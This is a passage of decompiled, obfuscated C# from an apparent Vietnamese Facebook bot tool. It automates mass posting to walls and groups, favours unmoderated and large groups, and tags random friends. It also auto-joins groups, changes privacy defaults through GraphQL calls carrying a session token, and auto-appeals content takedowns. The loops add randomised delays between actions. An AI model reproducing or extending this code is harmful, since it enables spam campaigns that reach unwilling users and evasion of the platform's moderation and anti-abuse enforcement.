										string aEBFB3A = "av=" + text3 + "&__user=" + text3 + "&__a=1&__dyn=&__csr=&__req=u&__hs=19156.HYP:comet_pkg.2.1.0.2.&dpr=1&__ccg=GOOD&__rev=1005672124&__s=k0bapp:d88xxt:tln68k&__hsi=7108569615822393545-0&__comet_req=1&fb_dtsg=" + text2 + "&jazoest=25337&lsd=&__spin_r=1005672124&__spin_b=trunk&__spin_t=1655092839&fb_api_caller_class=RelayModern&fb_api_req_friendly_name=CometPrivacySelectorSavePrivacyMutation&variables={\"input\":{\"privacy_mutation_token\":null,\"privacy_row_input\":{\"allow\":[],\"base_state\":\"EVERYONE\",\"deny\":[],\"tag_expansion_state\":\"UNSPECIFIED\"},\"privacy_write_id\":\"cHJpdmFjeV9zY29wZV9yZW5kZXJlcjp7ImlkIjo4Nzg3NjcwNzMzLCJjYXNjIjp0cnVlfQ\",\"render_location\":\"COMET_DEFAULT_PRIVACY_NUX\",\"actor_id\":\"" + text3 + "\",\"client_mutation_id\":\"1\"},\"privacySelectorRenderLocation\":\"COMET_DEFAULT_PRIVACY_NUX\",\"scale\":1,\"storyRenderLocation\":null,\"tags\":[]}&server_timestamps=true&doc_id=5125611420821355";
										string text4 = F22B49B9.E2081328("https://www.facebook.com/api/graphql/", aEBFB3A);
										if (text4.Contains("A server error"))
										{
											aEBFB3A = "av=" + text3 + "&__user=" + text3 + "&__a=1&__dyn=&__csr=&__req=u&__hs=19156.HYP:comet_pkg.2.1.0.2.&dpr=1&__ccg=GOOD&__rev=1005672124&__s=k0bapp:d88xxt:tln68k&__hsi=7108569615822393545-0&__comet_req=1&fb_dtsg=" + text2 + "&jazoest=25337&lsd=&__spin_r=1005672124&__spin_b=trunk&__spin_t=1655092839&fb_api_caller_class=RelayModern&fb_api_req_friendly_name=CometPrivacySelectorSavePrivacyMutation&variables={\"input\":{\"privacy_mutation_token\":null,\"privacy_row_input\":{\"allow\":[],\"base_state\":\"FRIENDS_OF_FRIENDS\",\"deny\":[],\"tag_expansion_state\":\"UNSPECIFIED\"},\"privacy_write_id\":\"cHJpdmFjeV9zY29wZV9yZW5kZXJlcjp7ImlkIjo4Nzg3NjcwNzMzLCJjYXNjIjp0cnVlfQ\",\"render_location\":\"COMET_DEFAULT_PRIVACY_NUX\",\"actor_id\":\"" + text3 + "\",\"client_mutation_id\":\"1\"},\"privacySelectorRenderLocation\":\"COMET_DEFAULT_PRIVACY_NUX\",\"scale\":1,\"storyRenderLocation\":null,\"tags\":[]}&server_timestamps=true&doc_id=5125611420821355";
											text4 = F22B49B9.E2081328("https://www.facebook.com/api/graphql/", aEBFB3A);
										}
										aEBFB3A = "av=" + text3 + "&__user=" + text3 + "&__a=1&__dyn=&__csr=&__req=v&__hs=19156.HYP:comet_pkg.2.1.0.2.&dpr=1&__ccg=GOOD&__rev=1005672124&__s=k0bapp:d88xxt:tln68k&__hsi=7108569615822393545-0&__comet_req=1&fb_dtsg=" + text2 + "&jazoest=25337&lsd=&__spin_r=1005672124&__spin_b=trunk&__spin_t=1655092839&fb_api_caller_class=RelayModern&fb_api_req_friendly_name=ProfileComposerDefaultPrivacyQuery&variables={}&server_timestamps=true&doc_id=3550752381709990";
										text4 = F22B49B9.E2081328("https://www.facebook.com/api/graphql/", aEBFB3A);
									}
									while (true)
									{
										if (flag2)
										{
											num4++;
											switch (num4)
											{
											case 1:
												break;
											default:
												goto end_IL_0073;
											case 2:
												method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Click vùng nhập bài...");
												F22B49B9.method_20(text);
												F22B49B9.E4A9D981(text);
												flag2 = F22B49B9.method_28(string_4, 30.0);
												continue;
											case 3:
											{
												if (!bool_6)
												{
													continue;
												}
												method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Nhập nội dung...");
												string text9 = "";
												lock (FBBA071E)
												{
													if (FBBA071E[DF11A624].Count == 0)
													{
														FBBA071E[DF11A624] = EAB8FD20(dictionary_11[DF11A624]);
													}
													text9 = FBBA071E[DF11A624][E638E032.random_0.Next(0, FBBA071E[DF11A624].Count)];
													FBBA071E[DF11A624].Remove(text9);
												}
												if (!(text9.Trim() != ""))
												{
													continue;
												}
												if (F22B49B9.A38B3714(string_4, text9))
												{
													F22B49B9.method_40(3.0);
													continue;
												}
												if (!flag)
												{
													flag = true;
													goto IL_003d;
												}
												goto end_IL_0073;
											}
											case 4:
												if (A336453C)
												{
													string text5 = "[aria-label^=\"Tag \"]";
													if (F22B49B9.method_28(text5, 10.0))
													{
														int num8 = 0;
														int num9 = E638E032.random_0.Next(EA956AB3, B138811A + 1);
														F22B49B9.DC108C3D(text5);
														F22B49B9.method_40(1.0);
														F22B49B9.FB967934(text5);
														F22B49B9.method_41(2, 3);
														while (true)
														{
															method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Đang tag {num8}/{num9}...");
															if (list.Count == 0)
															{
																break;
															}
															num8 = F22B49B9.F9AC8B01("[role=\"listbox\"] [aria-label^=\"Remove\"]");
															if (num8 >= num9)
															{
																break;
															}
															string text6 = list[E638E032.random_0.Next(list.Count)];
															list.Remove(text6);
															if (F22B49B9.D4AB1315("input[role=\"textbox\"]", text6) || F22B49B9.method_28("input[role=\"textbox\"]"))
															{
																bool flag5 = false;
																for (int l = 0; l < 10; l++)
																{
																	if (!F22B49B9.method_28("[role=\"listbox\"] li[role=\"option\"]"))
																	{
																		if (F22B49B9.method_28("//*[text()=\"No people found\"]"))
																		{
																			break;
																		}
																		F22B49B9.method_40(1.0);
																		continue;
																	}
																	flag5 = true;
																	break;
																}
																if (flag5)
																{
																	F22B49B9.method_40(2.0);
																	F22B49B9.method_12("input[role=\"textbox\"]");
																	F22B49B9.method_40(0.5);
																	F22B49B9.method_23("input[role=\"textbox\"]");
																	F22B49B9.method_41(A82B5892.method_4("nudDelayTagFrom"), A82B5892.method_4("nudDelayTagTo"));
																}
																F22B49B9.B6806203("input[role=\"textbox\"]");
																continue;
															}
															goto IL_003d;
														}
													}
												}
												F22B49B9.method_40(1.0);
												F22B49B9.FB967934("//*[@method=\"POST\"]//*[text()=\"Done\" or text()=\"done\"]");
												continue;
											case 5:
											{
												if (!F7B4D71C)
												{
													continue;
												}
												string text7 = "[aria-label^=\"Photo/\"]";
												if (!F22B49B9.method_28(text7, 30.0))
												{
													continue;
												}
												string text8 = "";
												int num10 = 0;
												int num11 = E638E032.random_0.Next(BFBA7D1F, int_8 + 1);
												List<string> list2 = GClass6.D32638B4(E9807EAD);
												F22B49B9.method_16("HTMLInputElement.prototype.click = function() { if(this.type !== 'file') HTMLElement.prototype.click.call(this); };");
												for (int m = 0; m < 10; m++)
												{
													F22B49B9.E4A9D981(text7);
													if (F22B49B9.method_28("form[method=\"POST\"] input[type=\"file\"]"))
													{
														break;
													}
													F22B49B9.method_40(1.0);
												}
												while (true)
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Đăng ảnh {num10}/{num11}...");
													if (list2.Count <= 0 || num10 >= num11)
													{
														break;
													}
													text8 = (bool_7 ? list2[0] : list2[E638E032.random_0.Next(0, list2.Count)]);
													list2.Remove(text8);
													F22B49B9.DF8C060A("form[method=\"POST\"] input[type=\"file\"]", text8);
													F22B49B9.method_41(1, 2);
													num10++;
												}
												F22B49B9.method_41(3, 5);
												continue;
											}
											case 6:
											{
												if (!F22B49B9.method_28("[role=\"dialog\"] form[method=\"POST\"] [aria-label=\"POST\" i]:not([aria-disabled=\"true\"])"))
												{
													continue;
												}
												method_123(int_3, string_2 + "Chờ {time}s...", E638E032.random_0.Next(int_6, int_7 + 1));
												method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Đang đăng...");
												F22B49B9.method_40(2.0);
												F22B49B9.FB967934("[role=\"dialog\"] form[method=\"POST\"] [aria-label=\"POST\" i]:not([aria-disabled=\"true\"])");
												for (int j = 0; j < 30; j++)
												{
													if (!F22B49B9.method_28("[role=\"dialog\"] form[method=\"POST\"] [aria-label=\"POST\" i]:not([aria-disabled=\"true\"])"))
													{
														break;
													}
													if (!F22B49B9.method_94())
													{
														method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Đăng thành công...");
														F22B49B9.method_40(1.0);
														continue;
													}
													return -4;
												}
												bool flag4 = false;
												for (int k = 0; k < 60; k++)
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Đang đăng {k}/60(s)...");
													if (F22B49B9.method_28("[aria-live=\"assertive\"]"))
													{
														F22B49B9.method_40(1.0);
														continue;
													}
													flag4 = true;
													break;
												}
												if (!flag4)
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Mạng lag quá...");
													continue;
												}
												F22B49B9.method_40(5.0);
												if (!F22B49B9.method_94())
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num + 1}/{num2}): Đăng thành công...");
													continue;
												}
												return -4;
											}
											}
											goto IL_0093;
										}
										GClass6.smethod_56(F22B49B9, null, "HDDangStatusV2: stt" + num4);
										break;
									}
									break;
								}
								return -1;
							}
							end_IL_0073:;
						}
						catch
						{
						}
						int_9 = 1;
						num++;
						method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num}/{num2})...");
						if (num < num2)
						{
							F22B49B9.method_41(CCB0B1B1, int_5);
							continue;
						}
						break;
					}
					return -2;
				}
				break;
			}
		}
		catch
		{
		}
		F22B49B9.method_49();
		return num;
	}

	private int A488D29B(int int_3, string string_2, A00DA00E C929DF15, GClass8 gclass8_0, string string_3, string string_4)
	{
		int result = 0;
		try
		{
			int num = C929DF15.D9AD2D17(gclass8_0.method_4("nudSoLuongFrom"), gclass8_0.method_4("nudSoLuongTo"));
			int num2 = 0;
			int num3 = 0;
			int num4 = 0;
			int num5 = 3;
			C929DF15.method_14("https://mbasic.facebook.com/support/?num_to_show=1000");
			while (C929DF15.method_28("[href^=\"/support/view_details\"]|" + num3, 5.0) && num2 < num)
			{
				num2++;
				if (num4 >= num5)
				{
					break;
				}
				C929DF15.FB967934("[href^=\"/support/view_details\"]|" + num3);
				C929DF15.method_40(2.0);
				if (C929DF15.method_28("[href^=\"/support/reporter/remove/\"]"))
				{
					C929DF15.FB967934("[href^=\"/support/reporter/remove/\"]");
					C929DF15.method_40(2.0);
					C929DF15.FB967934("[action^=\"/support/reporter/do_remove/\"] [type=\"submit\"]");
					C929DF15.method_40(2.0);
					continue;
				}
				if (C929DF15.method_28("[href=\"/\"]"))
				{
					num3++;
					C929DF15.method_14("https://mbasic.facebook.com/support/?num_to_show=1000");
					C929DF15.method_40(2.0);
					continue;
				}
				C929DF15.method_14(C929DF15.method_13().Replace("https://mbasic.facebook.com/", "https://mobile.facebook.com/"));
				C929DF15.DA3199A8(0, "[href^=\"/a/preferences.php?fast_switch_site\"]");
				string text = C929DF15.D817272A(10.0, new List<string> { "[role=\"main\"] [type=\"submit\"]", "[role=\"main\"] [role=\"button\"]" });
				if (text != "")
				{
					C929DF15.method_56();
					C929DF15.method_16("var el = document.querySelectorAll('[role=\"main\"] [type=\"submit\"]'); el[el.length-1].click()");
					C929DF15.C497E611(30);
					bool flag = false;
					string text2 = C929DF15.method_13();
					C929DF15.method_56(text2);
					if (C929DF15.method_16("var output=0; document.querySelectorAll('[data-nt=\"NT:COMPONENT_SWITCH_V2\"] [data-nt=\"NT:IMAGE\"],span div[role=\"button\"]').forEach(e => {if(e.offsetParent!==null){output=1;e.click();return;}}) ; return output;").ToString() == "1")
					{
						flag = C929DF15.C497E611(30);
					}
					else if (text2.StartsWith("https://mobile.facebook.com/ix/takedown_flow/?takedown_objects_ids=") || text2.StartsWith("https://mobile.facebook.com/ixt/msite/screen/next/redirect/?serialized_state="))
					{
						flag = true;
					}
					if (flag)
					{
						bool flag2 = false;
						for (int i = 0; i < 10; i++)
						{
							text = C929DF15.D817272A(10.0, new List<string> { "[src=\"https://static.xx.fbcdn.net/rsrc.php/v3/y5/r/8A1N7Tvqroi.png\"]", "[data-nt-switch-case=\\'{\"v\":\"default\"}\\']", "span div[role=\"button\"]" });
							if (!(text == "") || !(text == "[src=\"https://static.xx.fbcdn.net/rsrc.php/v3/y5/r/8A1N7Tvqroi.png\"]"))
							{
								if (text == "[data-nt-switch-case=\\'{\"v\":\"default\"}\\']")
								{
									if (C929DF15.method_28("[data-nt-switch-case='{\"v\":\"disagree_with_decision\"}']"))
									{
										C929DF15.FB967934("[data-nt-switch-case='{\\\"v\\\":\\\"disagree_with_decision\\\"}']");
									}
									else if (C929DF15.method_28("[data-nt-switch-case='{\"v\":\"post does follow cs\"}']"))
									{
										C929DF15.FB967934("[data-nt-switch-case='{\"v\":\"post does follow cs\"}']");
									}
									else
									{
										C929DF15.method_16("document.querySelector('[data-nt-switch-case=\\'{\"v\":\"default\"}\\']').click()");
									}
									C929DF15.method_40(3.0);
								}
								if (text == "span div[role=\"button\"]" || C929DF15.method_28("span div[role=\"button\"]", 10.0))
								{
									C929DF15.method_56();
									C929DF15.method_16("var nodes = document.querySelectorAll('span div[role=\"button\"]'); nodes[nodes.length-1].click()");
									if (!C929DF15.C497E611(30))
									{
										break;
									}
								}
								C929DF15.method_40(3.0);
								continue;
							}
							flag2 = true;
							break;
						}
						if (!flag2)
						{
							num4++;
						}
					}
					else
					{
						num4++;
					}
				}
				else
				{
					num4++;
				}
				if (num4 < num5)
				{
					C929DF15.method_14("https://mbasic.facebook.com/support/?num_to_show=1000");
					C929DF15.method_40(2.0);
					continue;
				}
				break;
			}
		}
		catch
		{
		}
		return result;
	}

	private int method_64(int FF0F038A, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3)
	{
		bool flag = false;
		try
		{
			int num;
			do
			{
				a00DA00E_0.method_14("https://mobile.facebook.com/profile.php");
				a00DA00E_0.method_40(2.0);
				num = a00DA00E_0.C3250D05();
				if (num != 1 || flag)
				{
					break;
				}
				flag = true;
				a00DA00E_0.method_48();
			}
			while (a00DA00E_0.B33FF529() == 1);
			if (num == 1 || num == 3)
			{
				a00DA00E_0.method_105(gclass8_0);
			}
			else
			{
				method_65(FF0F038A, string_2, a00DA00E_0, gclass8_0, string_3);
			}
		}
		catch (Exception)
		{
		}
		if (flag)
		{
			a00DA00E_0.method_49();
		}
		return 0;
	}

	private int method_65(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 F21DE72F, string string_3)
	{
		int minValue = F21DE72F.method_4("nudSoLuongBaiFrom");
		int num = F21DE72F.method_4("nudSoLuongBaiTo");
		int num2 = E638E032.random_0.Next(minValue, num + 1);
		bool flag = F21DE72F.method_5("ckbOnlyDeleteTagPost");
		int fCAC748E = F21DE72F.method_4("nudDelayFrom");
		int e29F = F21DE72F.method_4("nudDelayTo");
		string text = "[data-sigil=\"story-popup-causal-init\"]>a";
		string text2 = "[data-sigil=\" m-layer-root storyFlyout\"]:not([style*=\"display: none\"]) [data-sigil=\"touchable touchable removeStoryButton enabled_action\"]";
		string text3 = "[data-sigil=\" m-layer-root storyFlyout\"]:not([style*=\"display: none\"]) [data-sigil=\"touchable touchable afroDirectAction enabled_action\"]";
		string text4 = "[role=\"dialog\"]:not([style*=\"display: none\"]) [href^=\"/trust/afro/direct_action_execute?hideable_token=\"]";
		int num3 = 0;
		for (int i = 0; i < num2 + 10 && a00DA00E_0.method_28(text, 3.0); i++)
		{
			method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num3 + 1}/{num2})...");
			a00DA00E_0.method_20(text);
			a00DA00E_0.FB967934(text);
			a00DA00E_0.method_41(1, 2);
			if (flag)
			{
				string text5 = a00DA00E_0.D817272A(5.0, new List<string> { text2, text3 });
				if (text5 == "" || text5 == text2)
				{
					continue;
				}
				a00DA00E_0.D70C0BB0(0, new string[1] { text5 });
			}
			else if (!a00DA00E_0.D70C0BB0(5, new string[2] { text2, text3 }))
			{
				continue;
			}
			if (a00DA00E_0.D70C0BB0(5, new string[1] { text4 }))
			{
				a00DA00E_0.D38FD12D(text4, 30);
				num3++;
				if (num3 >= num2)
				{
					break;
				}
				D6AECB1B(int_3, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num3, num2, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
			}
		}
		return num3;
	}

	public int method_66(int int_3, string CDB31E04, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_2)
	{
		int num = gclass8_0.method_4("nudSoLuongFrom");
		int num2 = gclass8_0.method_4("nudSoLuongFrom");
		int num3 = gclass8_0.method_4("nudDelayFrom");
		int num4 = gclass8_0.method_4("nudDelayTo");
		bool flag = gclass8_0.method_5("ckbTuDongTraLoiCauHoi");
		List<string> bC0244B = gclass8_0.method_3("txtCauTraLoi");
		int num5 = 0;
		bool flag2 = false;
		try
		{
			int num6;
			do
			{
				a00DA00E_0.method_14("https://m.facebook.com/groups/?ref=bookmarks");
				num6 = a00DA00E_0.method_122();
			}
			while (num6 == 1);
			if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
			{
				return -1;
			}
			int num7 = a00DA00E_0.C3250D05();
			if (num7 == 1)
			{
				if (!flag2)
				{
					flag2 = true;
					a00DA00E_0.method_48();
					a00DA00E_0.B33FF529();
					a00DA00E_0.method_14("https://www.facebook.com/groups/categories/");
				}
				a00DA00E_0.method_54();
			}
			if (num7 == 1)
			{
				a00DA00E_0.method_96(num, num2, num3, num4, flag, bC0244B);
			}
			else
			{
				EAB8FD20(bC0244B);
				string text = "";
				string text2 = "";
				int num8 = 0;
				int num9 = a00DA00E_0.D9AD2D17(num, num2);
				if (a00DA00E_0.method_28("#root > div > div > div > div > div:nth-child(1) > div a", 10.0))
				{
					a00DA00E_0.F51C9FAA("#root > div > div > div > div > div:nth-child(1) > div a");
					a00DA00E_0.method_41(2, 3);
					text2 = a00DA00E_0.method_13();
					if (a00DA00E_0.method_28("[data-sigil=\"context-layer-root content-pane\"] > div> div>div>div button", 10.0))
					{
						while (a00DA00E_0.DC108C3D("[data-sigil=\"context-layer-root content-pane\"] > div> div>div>div button|" + num8))
						{
							num6 = a00DA00E_0.method_122();
							if (num6 == 1)
							{
								a00DA00E_0.method_14("https://m.facebook.com/groups/?ref=bookmarks");
							}
							else if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
							{
								return -1;
							}
							if (num5 == num9)
							{
								break;
							}
							a00DA00E_0.method_40(1.0);
							if (!a00DA00E_0.F51C9FAA("[data-sigil=\"context-layer-root content-pane\"] > div> div>div>div button|" + num8))
							{
								continue;
							}
							a00DA00E_0.method_41(3, 5);
							text = a00DA00E_0.method_13();
							if (text != text2)
							{
								num8 = 0;
								if (flag && a00DA00E_0.method_28("textarea", 5.0))
								{
									a00DA00E_0.method_41(2, 3);
									GClass7.smethod_0(a00DA00E_0, bC0244B);
									if (a00DA00E_0.F51C9FAA("[use=\"primary\"]"))
									{
										a00DA00E_0.method_41(2, 3);
									}
								}
								a00DA00E_0.method_14(text2);
							}
							else
							{
								num8++;
							}
							num5++;
							D6AECB1B(int_3, CDB31E04 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num5}/{num9}), đợi {{time}}s...", num3, num4);
						}
					}
				}
			}
		}
		catch
		{
		}
		if (flag2)
		{
			a00DA00E_0.method_49();
		}
		return num5;
	}

	private int FF0555B3(int B8894509, string E43BB838, A00DA00E A52039A4, GClass8 BD8336B2, string string_2, string DA9845AA)
	{
		int fCAC748E = BD8336B2.method_4("nudDelayFrom");
		int num = BD8336B2.method_4("nudDelayTo");
		bool flag = BD8336B2.method_5("ckbVanBan");
		bool flag2 = BD8336B2.method_5("ckbXoaNoiDung");
		bool flag3 = BD8336B2.method_5("ckbUseBackground");
		bool flag4 = BD8336B2.method_5("ckbAnh");
		int minValue = BD8336B2.method_4("nudSoLuongAnhFrom");
		int num2 = BD8336B2.method_4("nudSoLuongAnhTo");
		bool flag5 = BD8336B2.method_5("ckbUseAvatar");
		bool flag6 = BD8336B2.method_5("ckbXoaAnh");
		bool flag7 = BD8336B2.method_5("ckbDangBaiLenTuong");
		int num3 = BD8336B2.method_4("nudCountWallFrom");
		int int_ = BD8336B2.method_4("nudCountWallTo");
		bool flag8 = BD8336B2.method_5("ckbDangBaiLenNhom");
		int minValue2 = BD8336B2.method_4("nudCountGroupFrom");
		int num4 = BD8336B2.method_4("nudCountGroupTo");
		int num5 = BD8336B2.method_4("typePost");
		List<string> list_0 = BD8336B2.method_3("lstNhomTuNhap");
		bool flag9 = BD8336B2.method_5("ckbChiDangNhomDaThamGia");
		bool flag10 = BD8336B2.method_5("ckbXoaNhomDaDang");
		bool flag11 = BD8336B2.method_5("ckbUuTienMbasic");
		bool flag12 = BD8336B2.method_5("ckbOnlyDangNhomKhongKiemDuyet");
		bool flag13 = BD8336B2.method_5("ckbUuTienNhomNhieuThanhVien");
		bool flag14 = BD8336B2.method_5("ckbKhongDangTrung");
		bool flag15 = BD8336B2.method_5("ckbTuongTac");
		bool flag16 = BD8336B2.method_5("ckbTuongTacBaiVietDaDang");
		BD8336B2.method_5("ckbDangBaiLenPage");
		BD8336B2.method_4("nudCountPageFrom");
		BD8336B2.method_4("nudCountPageTo");
		bool flag17 = BD8336B2.method_5("ckbCopyPost");
		bool e594CE = BD8336B2.method_5("ckbXoaIdPostDaDung");
		bool flag18 = BD8336B2.method_5("ckbXoaHashtag");
		bool flag19 = BD8336B2.method_5("ckbThemVaoCuoiNoiDung");
		string text = BD8336B2.method_1("txtNoiDungThemVaoCuoi");
		int num6 = 0;
		bool flag20 = false;
		if (flag4)
		{
			string aF3E8FA = BD8336B2.method_1("txtPathAnh");
			lock (B9AB6888)
			{
				if (!B9AB6888.ContainsKey(DA9845AA))
				{
					B9AB6888.Add(DA9845AA, GClass6.D32638B4(aF3E8FA));
				}
			}
			if (B9AB6888[DA9845AA].Count == 0)
			{
				goto IL_1846;
			}
		}
		if (flag14 && !dictionary_25.ContainsKey(DA9845AA))
		{
			dictionary_25.Add(DA9845AA, new List<string>());
		}
		new List<string>();
		List<string> list = new List<string>();
		try
		{
			if (flag5)
			{
				ADBF772A.smethod_3(A52039A4.D21BA33B, bool_0: true);
			}
			string text2 = method_67(flag17, e594CE, DA9845AA, A52039A4);
			if (flag7)
			{
				method_123(B8894509, E43BB838 + GClass18.EB2AF72C("Đăng tường") + "...");
				num6 = 0;
				int num7 = GClass6.F5939B1A(num3, int_);
				for (int i = 0; i < num7; i++)
				{
					method_123(B8894509, E43BB838 + string.Format(GClass18.EB2AF72C("Đang đăng tường") + " ({0}/{1})", num6 + 1, num7) + "...");
					while (true)
					{
						if (!flag11)
						{
							A52039A4.method_14("https://mobile.facebook.com/profile.php");
						}
						else
						{
							A52039A4.method_14("https://mbasic.facebook.com/profile.php");
						}
						int num8 = A52039A4.method_122();
						if (num8 == 1)
						{
							continue;
						}
						if (!new List<int> { -3, -2, -1, 2 }.Contains(num8))
						{
							int num9 = A52039A4.C3250D05();
							if (num9 == 1 || num9 == 3)
							{
								if (num9 == 1 && !flag20)
								{
									flag20 = true;
									A52039A4.method_48();
									if (A52039A4.B33FF529() == 1)
									{
										continue;
									}
								}
								(string content, bool isUseBackground, List<string> lstPathImage) tuple = method_68(BD8336B2, A52039A4.D21BA33B, text2, DA9845AA);
								var (text3, _, _) = tuple;
								_ = tuple.isUseBackground;
								List<string> item = tuple.lstPathImage;
								if (flag18)
								{
									text3 = Regex.Replace(text3, "#\\w+", "").Trim();
								}
								bool flag21 = false;
								switch (num9)
								{
								case 1:
									flag21 = A52039A4.E320DE05(0, "", text3, flag3, item);
									break;
								case 3:
									flag21 = A52039A4.method_101(text3, item);
									break;
								}
								if (flag21)
								{
									if (flag6 && !flag17)
									{
										GClass6.smethod_67(item);
									}
									num6++;
									D6AECB1B(B8894509, E43BB838 + string.Format(GClass18.EB2AF72C("Đang đăng tường") + " ({0}/{1})", num6, num7) + ", đợi {time}s...", fCAC748E, num);
								}
							}
							else
							{
								if (!A52039A4.D70C0BB0(10, new string[2] { "[data-sigil=\"show_composer\"]", "#timelineBody > div > div > div > div:nth-child(2)" }))
								{
									break;
								}
								A52039A4.method_40(2.0);
								if (A52039A4.method_28("[data-sigil=\"touchable aaa_public\"]"))
								{
									A52039A4.F51C9FAA("[data-sigil=\"touchable aaa_public\"]");
								}
								string text4 = A52039A4.D817272A(10.0, new List<string> { "[data-sigil=\"composer-textarea m-textarea-input\"]", "[data-sigil=\"m-textarea-input composer-textarea\"]", "[data-sigil=\"m-textarea-input composer-placeholder-textarea\"]" });
								if (!(text4 != ""))
								{
									break;
								}
								if (!A52039A4.method_28("input[value=\"300645083384735\"]"))
								{
									A52039A4.method_40(1.0);
									if (A52039A4.F51C9FAA("#m_composer_privacy_selector #m_privacy_button_text_id"))
									{
										if (A52039A4.method_28("input[value=\"300645083384735\"]", 5.0))
										{
											A52039A4.method_56();
											A52039A4.method_40(1.0);
											A52039A4.FB967934("input[value=\"300645083384735\"]");
											if (!A52039A4.C497E611(3))
											{
												A52039A4.method_16("document.querySelector('#m_composer_set_as_default_privacy_selector').checked=true;");
												A52039A4.method_40(1.0);
												A52039A4.F51C9FAA("#modalDialogView button[type=\"submit\"]");
												A52039A4.method_40(1.0);
											}
										}
										else
										{
											A52039A4.method_16("document.querySelector('[data-sigil=\"dialog-cancel-button\"]').click()");
										}
									}
								}
								if (flag17)
								{
									string text5 = "";
									text5 = File.ReadAllText(text2 + "\\noidung.txt");
									if (flag19)
									{
										text5 = text5 + "\r\n" + text;
									}
									A52039A4.D4AB1315(text4, text5);
									A52039A4.method_40(2.0);
								}
								else if (flag)
								{
									string text6 = "";
									if (flag2)
									{
										lock (F9AD4699)
										{
											if (F9AD4699[DA9845AA].Count > 0)
											{
												text6 = F9AD4699[DA9845AA].smethod_7();
												F9AD4699[DA9845AA].Remove(text6);
											}
										}
									}
									else if (F9AD4699[DA9845AA].Count > 0)
									{
										text6 = F9AD4699[DA9845AA].smethod_7();
									}
									A52039A4.D4AB1315(text4, text6);
									A52039A4.method_40(2.0);
									if (flag3)
									{
										int num10 = A52039A4.F9AC8B01("#structured_composer_form div[aria-label]");
										if (num10 > 0)
										{
											A52039A4.F51C9FAA("#structured_composer_form div[aria-label]|" + E638E032.random_0.Next(1, num10));
											A52039A4.method_41(2, 3);
										}
									}
								}
								int num11 = 0;
								List<string> list2 = new List<string>();
								if (flag17)
								{
									List<string> list3 = GClass6.D32638B4(text2 + "\\image");
									for (int j = 0; j < list3.Count; j++)
									{
										if (A52039A4.DF8C060A("#photo_input", list3[j]))
										{
											num11++;
										}
										A52039A4.method_40(1.0);
									}
								}
								else if (flag4)
								{
									if (flag5)
									{
										string string_3 = GClass23.smethod_0() + "\\avatar\\" + A52039A4.D21BA33B + ".png";
										A52039A4.DF8C060A("#photo_input", string_3);
										A52039A4.method_40(1.0);
										num11++;
									}
									else
									{
										List<string> list4 = new List<string>(B9AB6888[DA9845AA]);
										int num12 = E638E032.random_0.Next(minValue, num2 + 1);
										for (int k = 0; k < num12; k++)
										{
											string text7 = "";
											if (flag6)
											{
												lock (B9AB6888[DA9845AA])
												{
													while (string.IsNullOrEmpty(text7) && B9AB6888[DA9845AA].Count != 0)
													{
														text7 = B9AB6888[DA9845AA].OrderBy((string D0AA743B) => Guid.NewGuid()).FirstOrDefault();
														B9AB6888[DA9845AA].Remove(text7);
														if (!File.Exists(text7))
														{
															text7 = "";
														}
													}
												}
											}
											else
											{
												while (string.IsNullOrEmpty(text7) && list4.Count != 0)
												{
													text7 = list4.OrderBy((string CFBF0292) => Guid.NewGuid()).FirstOrDefault();
													list4.Remove(text7);
													if (!File.Exists(text7))
													{
														B9AB6888[DA9845AA].Remove(text7);
														text7 = "";
													}
												}
											}
											if (text7 != "" && File.Exists(text7))
											{
												list2.Add(text7);
												if (A52039A4.DF8C060A("#photo_input", text7))
												{
													num11++;
												}
												A52039A4.method_40(1.0);
											}
										}
									}
								}
								try
								{
									for (int l = 0; l < 120; l++)
									{
										if (Convert.ToInt32(A52039A4.method_16("return (document.querySelectorAll('#structured_composer_form [role=\"presentation\"] img').length+'')").ToString()) >= num11 && A52039A4.F9AC8B01("#structured_composer_form [role=\"presentation\"]>div") == A52039A4.F9AC8B01("#structured_composer_form [role=\"presentation\"] img"))
										{
											break;
										}
										A52039A4.method_40(1.0);
									}
								}
								catch
								{
								}
								for (int m = 0; m < 10; m++)
								{
									if (A52039A4.method_16("return (document.querySelector('[data-sigil=\"touchable submit_composer\"]').value)").ToString() != "")
									{
										break;
									}
									A52039A4.method_40(1.0);
								}
								if (!A52039A4.F51C9FAA("#composer-main-view-id > div > div > div:nth-child(3) > div button"))
								{
									break;
								}
								A52039A4.method_41(3, 5);
								for (int n = 0; n < 60; n++)
								{
									if (!A52039A4.method_94())
									{
										try
										{
											GClass6.smethod_47(1.0);
											if (!Convert.ToBoolean(A52039A4.method_16("var x='false'; if(document.querySelector('[data-sigil=\"inprogress\"]')!=null) x=(document.querySelector('[data-sigil=\"inprogress\"]').getAttribute('style')=='')+''; return x")))
											{
												break;
											}
										}
										catch
										{
											break;
										}
										continue;
									}
									return -4;
								}
								if (flag6)
								{
									GClass6.smethod_67(list2);
								}
								num6++;
								method_123(B8894509, E43BB838 + string.Format(GClass18.EB2AF72C("Đang đăng tường") + " ({0}/{1})", num6, num7) + ", đợi {time}s...", GClass6.F5939B1A(fCAC748E, num));
							}
							break;
						}
						return -1;
					}
					if (!A52039A4.method_94())
					{
